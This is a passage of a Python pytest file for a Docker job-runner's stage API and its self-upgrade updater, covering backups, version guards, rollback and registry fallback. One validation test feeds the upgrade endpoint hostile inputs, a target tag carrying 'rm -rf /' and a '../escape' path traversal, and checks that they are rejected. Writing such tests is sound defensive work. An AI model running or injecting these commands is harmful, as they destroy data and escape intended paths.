        required_images="pies-plugin-base:latest",
    )
    settings_b.stage_root.mkdir(parents=True, exist_ok=True)
    settings_b.plugin_source_root.mkdir(parents=True, exist_ok=True)
    client_b = TestClient(
        create_app(
            settings=settings_b,
            service=DockerJobRunnerService(settings_b, client=fake_docker),  # type: ignore[arg-type]
        )
    )

    (settings_a.stage_root / "1--solve-r1" / "in").mkdir(parents=True)
    (settings_b.stage_root / "1--solve-r1" / "in").mkdir(parents=True)
    payload = {
        "attempt_id": "1",
        "stage_id": "solve",
        "stage_execution_id": "1--solve-r1",
        "image": "pies-plugin/ies.solver.highs:1.16.1",
        "cpu_cores": 1.0,
        "memory_mb": 256,
    }
    resp_a = client_a.post("/v1/stages/start", json=payload)
    resp_b = client_b.post("/v1/stages/start", json=payload)
    assert resp_a.status_code == 200
    assert resp_b.status_code == 200
    assert resp_a.json()["container_name"] != resp_b.json()["container_name"]
    assert client_a.get("/v1/stages").json()["total"] == 1
    assert client_b.get("/v1/stages").json()["total"] == 1
    assert client_a.get("/v1/stages/1--solve-r1").json()["container_name"] == resp_a.json()["container_name"]
    assert client_b.get("/v1/stages/1--solve-r1").json()["container_name"] == resp_b.json()["container_name"]

    # 显式 container_name_prefix 生效
    settings_p = JobRunnerSettings(
        stage_root=tmp_path / "stack_p" / "stages",
        host_stage_root=tmp_path / "stack_p" / "stages",
        plugin_source_root=tmp_path / "stack_p" / "plugin_builds",
        required_images="pies-plugin-base:latest",
        container_name_prefix="pies-custom",
    )
    (settings_p.stage_root / "1--solve-r1" / "in").mkdir(parents=True)
    settings_p.plugin_source_root.mkdir(parents=True, exist_ok=True)
    client_p = TestClient(
        create_app(
            settings=settings_p,
            service=DockerJobRunnerService(settings_p, client=fake_docker),  # type: ignore[arg-type]
        )
    )
    resp_p = client_p.post("/v1/stages/start", json=payload)
    assert resp_p.status_code == 200
    assert resp_p.json()["container_name"] == "pies-custom-1--solve-r1"


def test_inspect_stage_captures_stderr_tail_on_nonzero_exit(tmp_path: Path) -> None:
    """P0-5: 非零退出容器在 inspect 响应中带回尾部 stderr 诊断。"""
    client, fake_docker, settings = _make_client(tmp_path)
    (settings.stage_root / "exec-err" / "in").mkdir(parents=True)
    err_msg = b"Traceback...\nLoweringUnsupportedError: VAT pool missing upper bound\n"
    ns = DockerJobRunnerService(settings, client=fake_docker)._runner_namespace()  # type: ignore[arg-type]
    container = _FakeContainer(
        container_id="cid-err-1",
        name="pies-stage-exec-err",
        image="pies-plugin/ies.generator.highs_milp:1.1.0",
        labels={
            LABEL_MANAGED: "true",
            LABEL_ATTEMPT_ID: "att-err",
            LABEL_STAGE_ID: "generate",
            LABEL_STAGE_EXECUTION_ID: "exec-err",
            LABEL_WORKSPACE_REL: "exec-err",
            LABEL_RUNNER_NAMESPACE: ns,
        },
        state={
            "Status": "exited",
            "Running": False,
            "ExitCode": 1,
            "OOMKilled": False,
            "StartedAt": "2026-12-07T01:00:00Z",
            "FinishedAt": "2026-12-07T01:00:05Z",
        },
        stderr_bytes=err_msg,
    )
    fake_docker.containers.containers.append(container)
    resp = client.get("/v1/stages/exec-err")
    assert resp.status_code == 200
    body = resp.json()
    assert body["exit_code"] == 1
    assert "LoweringUnsupportedError: VAT pool missing upper bound" in body["stderr_tail"]


def test_system_upgrade_endpoint_lifecycle_validation_and_reconcile(tmp_path: Path) -> None:
    """POST/GET /v1/system/upgrade: 参数校验、脱离 Compose 的 pies-updater 启动、冲突与异常退出对账。"""
    # 1. 未配置 host_deploy_dir 时拒绝触发（400），GET 返回 idle
    client_unconf, _, _ = _make_client(tmp_path / "unconf")
    assert client_unconf.get("/v1/system/upgrade").json()["status"] == "idle"
    r_no_dir = client_unconf.post(
        "/v1/system/upgrade",
        json={"target_tag": "v2.1.0", "image_prefix": "ghcr.io/thermaleng"},
    )
    assert r_no_dir.status_code == 400
    assert "PIES_JOB_RUNNER_HOST_DEPLOY_DIR" in r_no_dir.json()["detail"]

    # 2. 非法 target_tag / image_prefix / infra_prefix 被 Pydantic 严格拒绝（422）
    deploy_dir = tmp_path / "deploy"
    deploy_dir.mkdir(parents=True)
    client, fake_docker, settings = _make_client(
        tmp_path / "conf",
        host_deploy_dir=deploy_dir,
        updater_image="ghcr.io/thermaleng/pies-job-runner:v2.0.0",
    )
    for bad_payload in (
        {"target_tag": "main; rm -rf /", "image_prefix": "ghcr.io/thermaleng"},
        {"target_tag": "v2.1.0", "image_prefix": "../escape"},
        {"target_tag": "v2.1.0", "image_prefix": "ghcr.io/thermaleng", "infra_prefix": "bad prefix"},
    ):
        assert client.post("/v1/system/upgrade", json=bad_payload).status_code == 422

    # 3. 正常触发：创建并启动 auto_remove=True 的独立 pies-updater 容器，写入共享状态文件
    r_start = client.post(
        "/v1/system/upgrade",
        json={
            "target_tag": "v2.1.0",
            "image_prefix": "ccr.ccs.tencentyun.com/pies/",
            "infra_prefix": "ccr.ccs.tencentyun.com/pies",
            "from_version": "2.0.0",
            "compose_schema_version": 1,
        },
    )
    assert r_start.status_code == 200, r_start.text
    body = r_start.json()
    assert body["status"] == "pulling"
    assert body["job_id"].startswith("upg-")
    assert body["image_prefix"] == "ccr.ccs.tencentyun.com/pies"
    assert body["infra_prefix"] == "ccr.ccs.tencentyun.com/pies/"
    assert (settings.system_status_dir / "upgrade-status.json").is_file()

    assert len(fake_docker.containers.create_calls) == 1
    call = fake_docker.containers.create_calls[0]
    assert call["name"] == "pies-updater"
    assert call["image"] == "ghcr.io/thermaleng/pies-job-runner:v2.0.0"
    assert call["auto_remove"] is True
    assert call["working_dir"] == str(deploy_dir)
    mount_targets = {m["Target"]: m["Source"] for m in call["mounts"]}
    assert mount_targets["/var/run/docker.sock"] == "/var/run/docker.sock"
    assert mount_targets[str(deploy_dir)] == str(deploy_dir)
    assert mount_targets["/data"] == str(settings.host_stage_root.parent)  # type: ignore[union-attr]
    updater_c = fake_docker.containers.get("pies-updater")
    assert updater_c.start_calls == 1

    # 4. 升级进行中再次触发返回 409
    r_dup = client.post(
        "/v1/system/upgrade",
        json={"target_tag": "v2.1.0", "image_prefix": "ccr.ccs.tencentyun.com/pies"},
    )
    assert r_dup.status_code == 409

    # 5. 容器仍在运行时 GET 保持 pulling
    assert client.get("/v1/system/upgrade").json()["status"] == "pulling"

    # 6. 若 pies-updater 容器异常退出且未写终态，GET 自动对账为 failed
    updater_c.removed = True
    r_reconciled = client.get("/v1/system/upgrade")
    assert r_reconciled.status_code == 200
    rec_body = r_reconciled.json()
    assert rec_body["status"] == "failed"
    assert rec_body["finished_at"] is not None
    assert rec_body["error"]


def test_updater_env_helpers_and_semver() -> None:
    assert updater.parse_semver_tuple("v2.1.0") == (2, 1, 0)
    assert updater.parse_semver_tuple("2.10.3-rc1") == (2, 10, 3)
    assert updater.parse_semver_tuple("latest") is None
    assert updater.semver_lt("2.0.0", "2.1.0") is True
    assert updater.semver_lt("2.1.0", "2.1.0") is False
    assert updater.semver_lt("2.10.0", "2.9.9") is False


def test_updater_upsert_env_vars_and_backup_contract(tmp_path: Path, monkeypatch: Any) -> None:
    """备份归档须符合 ies.ops-backup@1.0.0（manifest.files 列表、objects.tar.gz 含 objects/ 根）。"""
    deploy_dir = tmp_path / "deploy"
    data_dir = tmp_path / "data"
    (data_dir / "objects" / "ab").mkdir(parents=True)
    (data_dir / "objects" / "ab" / "sample.bin").write_bytes(b"hello-pies")
    deploy_dir.mkdir(parents=True)
    env_path = deploy_dir / ".env"
    env_path.write_text("PIES_VERSION=v2.0.0\nPIES_DB_NAME=pies\n", encoding="utf-8")

    updater.upsert_env_vars(
        env_path,
        {"PIES_VERSION": "v2.1.0", "PIES_IMAGE_PREFIX": "ghcr.io/thermaleng"},
    )
    env_map = updater.read_env_map(env_path)
    assert env_map["PIES_VERSION"] == "v2.1.0"
    assert env_map["PIES_IMAGE_PREFIX"] == "ghcr.io/thermaleng"
    assert env_map["PIES_DB_NAME"] == "pies"

    class _Proc:
        returncode = 0
        stderr = b""
        stdout = b""

    def _fake_subprocess_run(args: list[str], **kwargs: Any) -> Any:
        if "pg_dump" in args and kwargs.get("stdout") is not None:
            kwargs["stdout"].write(b"PGDMP-FAKE-DUMP")
            return _Proc()
        return _Proc()

    monkeypatch.setattr(updater.subprocess, "run", _fake_subprocess_run)

    archive_path = updater._create_pre_upgrade_backup(
        deploy_dir=deploy_dir,
        data_dir=data_dir,
        env={},
        db_user="pies",
        db_name="pies",
        from_version="2.0.0",
        ts="20261224T060000Z",
    )
    assert archive_path.is_file()
    assert Path(f"{archive_path}.sha256").is_file()

    with tarfile.open(archive_path, "r:gz") as tf:
        manifest = json.loads(tf.extractfile("pies-backup/manifest.json").read().decode("utf-8"))  # type: ignore[union-attr]
        assert manifest["schema"] == "ies.ops-backup"
        assert manifest["schema_version"] == "1.0.0"
        # scripts/pies-ops.sh verify 强制要求 manifest.files 为非空字符串数组，包含 db.dump 与 objects.tar.gz
        assert isinstance(manifest["files"], list), f"expected list, got {type(manifest['files']).__name__}"
        assert "db.dump" in manifest["files"]
        assert "objects.tar.gz" in manifest["files"]
        assert "config/.env" in manifest["files"]

        obj_bytes = tf.extractfile("pies-backup/objects.tar.gz").read()  # type: ignore[union-attr]
        with tarfile.open(fileobj=io.BytesIO(obj_bytes), mode="r:gz") as otf:
            names = otf.getnames()
            # scripts/pies-ops.sh restore 强制要求 objects.tar.gz 顶层包含 objects/ 目录
            assert any(n == "objects" or n.startswith("objects/") for n in names), names
            assert "objects/ab/sample.bin" in names


def test_updater_prepull_guards_and_latest_pinning(tmp_path: Path, monkeypatch: Any) -> None:
    """停服前校验 compose-schema / min-upgrade-from；latest 自动锁定 release-tag 并设置 PWD。"""
    deploy_dir = tmp_path / "deploy"
    data_dir = tmp_path / "data"
    deploy_dir.mkdir(parents=True)
    (data_dir / "objects").mkdir(parents=True)
    (deploy_dir / "docker-compose.yml").write_text("name: pies\n", encoding="utf-8")
    (deploy_dir / ".env").write_text(
        "PIES_VERSION=v2.0.0\nPIES_DB_NAME=pies\nPIES_DB_USER=pies\n",
        encoding="utf-8",
    )
    status_file = tmp_path / "status.json"

    # 1. compose-schema 不兼容在 pulling 阶段即中止（不执行 stop）
    commands_seen: list[list[str]] = []

    def _fake_run_cmd(args: list[str], **kwargs: Any) -> Any:
        commands_seen.append(list(args))

        class _R:
            returncode = 0
            stdout = ""
            stderr = ""

        return _R()

    monkeypatch.setattr(updater, "_run_cmd", _fake_run_cmd)
    monkeypatch.setattr(
        updater,
        "_inspect_image_labels",
        lambda _ref: {"fun.maopao.pies.compose-schema": "2", "fun.maopao.pies.min-upgrade-from": "2.0.0"},
    )
    rc_schema = updater.run_upgrade(
        deploy_dir=deploy_dir,
        data_dir=data_dir,
        status_file=status_file,
        job_id="upg-schema",
        target_tag="v3.0.0",
        image_prefix="ghcr.io/thermaleng",
        infra_prefix="",
        from_version="2.0.0",
        compose_schema_version=1,
    )
    assert rc_schema == 1
    st = json.loads(status_file.read_text(encoding="utf-8"))
    assert st["status"] == "failed"
    assert "Compose" in st["error"]
    assert not any("stop" in c for c in commands_seen)

    # 2. min-upgrade-from 不满足在 pulling 阶段即中止（不执行 stop）
    commands_seen.clear()
    monkeypatch.setattr(
        updater,
        "_inspect_image_labels",
        lambda _ref: {"fun.maopao.pies.compose-schema": "1", "fun.maopao.pies.min-upgrade-from": "2.1.0"},
    )
    rc_min = updater.run_upgrade(
        deploy_dir=deploy_dir,
        data_dir=data_dir,
        status_file=status_file,
        job_id="upg-min",
        target_tag="v2.5.0",
        image_prefix="ghcr.io/thermaleng",
        infra_prefix="",
        from_version="2.0.0",
        compose_schema_version=1,
    )
    assert rc_min == 1
    st_min = json.loads(status_file.read_text(encoding="utf-8"))
    assert st_min["status"] == "failed"
    assert "2.1.0" in st_min["error"]
    assert not any("stop" in c for c in commands_seen)

    # 3. 成功路径：latest 锁定 v2.1.0、补打标签、传递 PWD=deploy_dir、写入 last-upgrade.json
    captured_compose_envs: list[dict[str, str]] = []
    tagged_pairs: list[tuple[str, str]] = []

    def _fake_run_cmd_ok(args: list[str], **kwargs: Any) -> Any:
        if len(args) >= 2 and args[0] == "docker" and args[1] == "compose":
            captured_compose_envs.append(dict(kwargs.get("env") or {}))
        if len(args) >= 4 and args[0] == "docker" and args[1] == "tag":
            tagged_pairs.append((args[2], args[3]))

        class _R:
            returncode = 0
            stdout = ""
            stderr = ""

        return _R()

    fake_backup = deploy_dir / "backups" / "pre-upgrade-test.tar.gz"
    fake_backup.parent.mkdir(parents=True, exist_ok=True)
    fake_backup.write_bytes(b"fake")

    monkeypatch.setattr(updater, "_run_cmd", _fake_run_cmd_ok)
    monkeypatch.setattr(
        updater,
        "_inspect_image_labels",
        lambda _ref: {
            "fun.maopao.pies.compose-schema": "1",
            "fun.maopao.pies.min-upgrade-from": "2.0.0",
            "fun.maopao.pies.release-tag": "v2.1.0",
        },
    )
    monkeypatch.setattr(
        updater,
        "_service_image_info",
        lambda _d, _e, s: (f"ghcr.io/thermaleng/pies-{s}:v2.0.0", f"sha256:{s}"),
    )
    monkeypatch.setattr(updater, "_create_pre_upgrade_backup", lambda **_kw: fake_backup)
    monkeypatch.setattr(updater, "_wait_backend_ready", lambda *_a, **_kw: True)
    monkeypatch.delenv("PWD", raising=False)

    rc_ok = updater.run_upgrade(
        deploy_dir=deploy_dir,
        data_dir=data_dir,
        status_file=status_file,
        job_id="upg-ok",
        target_tag="latest",
        image_prefix="ghcr.io/thermaleng",
        infra_prefix="",
        from_version="2.0.0",
        compose_schema_version=1,
    )
    assert rc_ok == 0
    st_ok = json.loads(status_file.read_text(encoding="utf-8"))
    assert st_ok["status"] == "succeeded"
    assert st_ok["pinned_tag"] == "v2.1.0"
    assert updater.read_env_map(deploy_dir / ".env")["PIES_VERSION"] == "v2.1.0"
    assert (deploy_dir / "backups" / "state" / "last-upgrade.json").is_file()
    assert (
        "ghcr.io/thermaleng/pies-backend:latest",
        "ghcr.io/thermaleng/pies-backend:v2.1.0",
    ) in tagged_pairs
    # 确保在脱离 shell 的容器中 docker compose 能正确解析 ${PWD}
    assert captured_compose_envs and all(env.get("PWD") == str(deploy_dir) for env in captured_compose_envs)


def test_updater_rollback_checks_backend_readiness(tmp_path: Path, monkeypatch: Any) -> None:
    """新版本就绪失败时自动回滚：就绪则 rolled_back，回滚后仍不就绪须报 failed。"""
    deploy_dir = tmp_path / "deploy"
    data_dir = tmp_path / "data"
    deploy_dir.mkdir(parents=True)
    (data_dir / "objects").mkdir(parents=True)
    (deploy_dir / "docker-compose.yml").write_text("name: pies\n", encoding="utf-8")
    (deploy_dir / ".env").write_text("PIES_VERSION=v2.0.0\n", encoding="utf-8")
    fake_backup = deploy_dir / "backups" / "pre-upgrade-rb.tar.gz"
    fake_backup.parent.mkdir(parents=True, exist_ok=True)
    fake_backup.write_bytes(b"fake")
    status_file = tmp_path / "status-rb.json"

    class _R:
        returncode = 0
        stdout = ""
        stderr = ""

    monkeypatch.setattr(updater, "_run_cmd", lambda *_a, **_kw: _R())
    monkeypatch.setattr(
        updater,
        "_inspect_image_labels",
        lambda _ref: {"fun.maopao.pies.compose-schema": "1"},
    )
    monkeypatch.setattr(updater, "_service_image_info", lambda _d, _e, _s: ("", ""))
    monkeypatch.setattr(updater, "_create_pre_upgrade_backup", lambda **_kw: fake_backup)
    monkeypatch.setattr(updater, "_restore_from_backup", lambda **_kw: None)

    # 1. 新版本不就绪 -> 回滚 -> 旧版本就绪 => rolled_back，且 .env 还原为 v2.0.0
    ready_seq = iter([False, True])
    monkeypatch.setattr(updater, "_wait_backend_ready", lambda *_a, **_kw: next(ready_seq))
    rc_rb = updater.run_upgrade(
        deploy_dir=deploy_dir,
        data_dir=data_dir,
        status_file=status_file,
        job_id="upg-rb-ok",
        target_tag="v2.1.0",
        image_prefix="ghcr.io/thermaleng",
        infra_prefix="",
        from_version="2.0.0",
        compose_schema_version=1,
    )
    assert rc_rb == 1
    assert json.loads(status_file.read_text(encoding="utf-8"))["status"] == "rolled_back"
    assert updater.read_env_map(deploy_dir / ".env")["PIES_VERSION"] == "v2.0.0"

    # 2. 新版本不就绪 -> 回滚 -> 旧版本同样不就绪 => 必须报 failed（不得误报 rolled_back）
    ready_seq_fail = iter([False, False])
    monkeypatch.setattr(updater, "_wait_backend_ready", lambda *_a, **_kw: next(ready_seq_fail))
    rc_rb_fail = updater.run_upgrade(
        deploy_dir=deploy_dir,
        data_dir=data_dir,
        status_file=status_file,
        job_id="upg-rb-fail",
        target_tag="v2.1.0",
        image_prefix="ghcr.io/thermaleng",
        infra_prefix="",
        from_version="2.0.0",
        compose_schema_version=1,
    )
    assert rc_rb_fail == 1
    assert json.loads(status_file.read_text(encoding="utf-8"))["status"] == "failed"


@pytest.mark.parametrize("rollback", [False, True])
@pytest.mark.parametrize("version_value", [
    '"v2.0.0"', '"v2.0.0" # pinned release', '"${PREVIOUS_RELEASE}"',
])
def test_updater_preserves_compose_env_parsing(
    tmp_path: Path, monkeypatch: Any, rollback: bool, version_value: str
) -> None:
    """Quoted/interpolated .env values stay with Compose during switching and rollback."""
    deploy_dir = tmp_path / "deploy"
    deploy_dir.mkdir()
    (deploy_dir / "docker-compose.yml").write_text("name: pies\n", encoding="utf-8")
    original_env = (
        'PREVIOUS_RELEASE=v2.0.0\n'
        f'PIES_VERSION={version_value}\n'
        'PIES_DB_NAME="${DB_STEM}_q"\n'
        'DB_STEM=pies\n'
        'PIES_DB_USER="user_q" # inline\n'
        'PIES_DB_PASSWORD="example-secret"\n'
        'PIES_PORT=8088\n'
        'PIES_APP_URL="http://localhost:${PIES_PORT}"\n'
    )
    env_path = deploy_dir / ".env"
    env_path.write_text(original_env, encoding="utf-8")
    upgrade_keys = {"PIES_VERSION", "PIES_IMAGE_PREFIX", "PIES_INFRA_PREFIX"}
    raw_keys = {"PREVIOUS_RELEASE", "PIES_DB_NAME", "DB_STEM", "PIES_DB_USER", "PIES_DB_PASSWORD",
                "PIES_PORT", "PIES_APP_URL"}
    for key in raw_keys:
        monkeypatch.delenv(key, raising=False)
    for key in upgrade_keys:
        monkeypatch.setenv(key, "stale-inherited-value")
    compose_envs: list[dict[str, str]] = []

    def fake_command(args: list[str], **kwargs: Any) -> Any:
        stdout = ""
        if args[:2] == ["docker", "compose"]:
            env = dict(kwargs["env"])
            compose_envs.append(env)
            assert raw_keys.isdisjoint(env)
            if "config" in args:
                assert upgrade_keys.isdisjoint(env)
                assert args[-3:] == ["config", "--format", "json"]
                stdout = json.dumps({"services": {
                    "postgres": {"environment": {
                        "POSTGRES_DB": "pies_q", "POSTGRES_USER": "user_q",
                    }},
                    "backend": {"image": "ghcr.io/thermaleng/pies-backend:v2.0.0"},
                }})
        return type("Result", (), {"returncode": 0, "stdout": stdout, "stderr": ""})()

    backup_path = tmp_path / "backup.tar.gz"
    backup_path.write_bytes(b"backup-stub")
    backup_calls: list[dict[str, Any]] = []
    restore_calls: list[dict[str, Any]] = []

    def fake_backup(**kwargs: Any) -> Path:
        backup_calls.append(kwargs)
        return backup_path

    ready_envs: list[dict[str, str]] = []
    ready_results = iter([False, True] if rollback else [True])

    def fake_ready(_deploy_dir: Path, env: dict[str, str], **_kwargs: Any) -> bool:
        ready_envs.append(dict(env))
        return next(ready_results)

    monkeypatch.setattr(updater, "_run_cmd", fake_command)
    monkeypatch.setattr(updater, "_inspect_image_labels", lambda _ref: {})
    monkeypatch.setattr(updater, "_service_image_info", lambda *_args: ("", ""))
    monkeypatch.setattr(updater, "_create_pre_upgrade_backup", fake_backup)
    monkeypatch.setattr(updater, "_restore_from_backup", lambda **kw: restore_calls.append(kw))
    monkeypatch.setattr(updater, "_wait_backend_ready", fake_ready)
    status_file = tmp_path / "status.json"
    rc = updater.run_upgrade(
        deploy_dir=deploy_dir, data_dir=tmp_path / "data", status_file=status_file,
        job_id="upg-env", target_tag="v2.1.0", image_prefix="ghcr.io/thermaleng",
        infra_prefix="", from_version="2.0.0", compose_schema_version=1,
    )
    assert rc == (1 if rollback else 0)
    assert json.loads(status_file.read_text())["status"] == (
        "rolled_back" if rollback else "succeeded"
    )
    for call in [*backup_calls, *restore_calls]:
        assert (call["db_name"], call["db_user"]) == ("pies_q", "user_q")
        assert (raw_keys | upgrade_keys).isdisjoint(call["env"])
    assert backup_calls and compose_envs
    assert ready_envs[0]["PIES_VERSION"] == "v2.1.0"
    assert all(raw_keys.isdisjoint(env) for env in ready_envs)
    if rollback:
        assert restore_calls
        assert upgrade_keys.isdisjoint(ready_envs[-1])
        assert env_path.read_text(encoding="utf-8") == original_env
    state_path = deploy_dir / "backups" / "state" / "last-upgrade.json"
    assert json.loads(state_path.read_text())["prev_pies_version"] == "v2.0.0"


def test_updater_pulling_falls_back_to_backup_registry(tmp_path: Path, monkeypatch: Any) -> None:
    """deployment.md 契约：pulling 阶段当前源拉取失败时自动回退备源并持久化生效前缀。"""
    deploy_dir = tmp_path / "deploy"
    data_dir = tmp_path / "data"
    deploy_dir.mkdir(parents=True)
    (data_dir / "objects").mkdir(parents=True)
    (deploy_dir / "docker-compose.yml").write_text("name: pies\n", encoding="utf-8")
    (deploy_dir / ".env").write_text("PIES_VERSION=v2.0.0\n", encoding="utf-8")
    fake_backup = deploy_dir / "backups" / "pre-upgrade-fb.tar.gz"
    fake_backup.parent.mkdir(parents=True, exist_ok=True)
    fake_backup.write_bytes(b"fake")
    status_file = tmp_path / "status-fb.json"

    tcr = "ccr.ccs.tencentyun.com/pies"
    acr = "crpi-ty6fp8mdtqs2ifv2.cn-hangzhou.personal.cr.aliyuncs.com/pies"
    pulled_prefixes: list[str] = []

    def _fake_run_cmd(args: list[str], **kwargs: Any) -> Any:
        if "pull" in args:
            prefix = (kwargs.get("env") or {}).get("PIES_IMAGE_PREFIX", "")
            pulled_prefixes.append(prefix)
            if prefix == tcr:
                raise RuntimeError("TCR unreachable")

        class _R:
            returncode = 0
            stdout = ""
            stderr = ""

        return _R()

    monkeypatch.setattr(updater, "_run_cmd", _fake_run_cmd)
    monkeypatch.setattr(
        updater,
        "_inspect_image_labels",
        lambda _ref: {"fun.maopao.pies.compose-schema": "1", "fun.maopao.pies.min-upgrade-from": "2.0.0"},
    )
    monkeypatch.setattr(updater, "_service_image_info", lambda _d, _e, _s: ("", ""))
    monkeypatch.setattr(updater, "_create_pre_upgrade_backup", lambda **_kw: fake_backup)
    monkeypatch.setattr(updater, "_wait_backend_ready", lambda *_a, **_kw: True)

    rc = updater.run_upgrade(
        deploy_dir=deploy_dir,
        data_dir=data_dir,
        status_file=status_file,
        job_id="upg-fb",
        target_tag="v2.1.0",
        image_prefix=tcr,
        infra_prefix=f"{tcr}/",
        from_version="2.0.0",
        compose_schema_version=1,
    )
    assert rc == 0
    assert pulled_prefixes == [tcr, acr]
    env_map = updater.read_env_map(deploy_dir / ".env")
    assert env_map["PIES_IMAGE_PREFIX"] == acr
    assert env_map["PIES_INFRA_PREFIX"] == f"{acr}/"
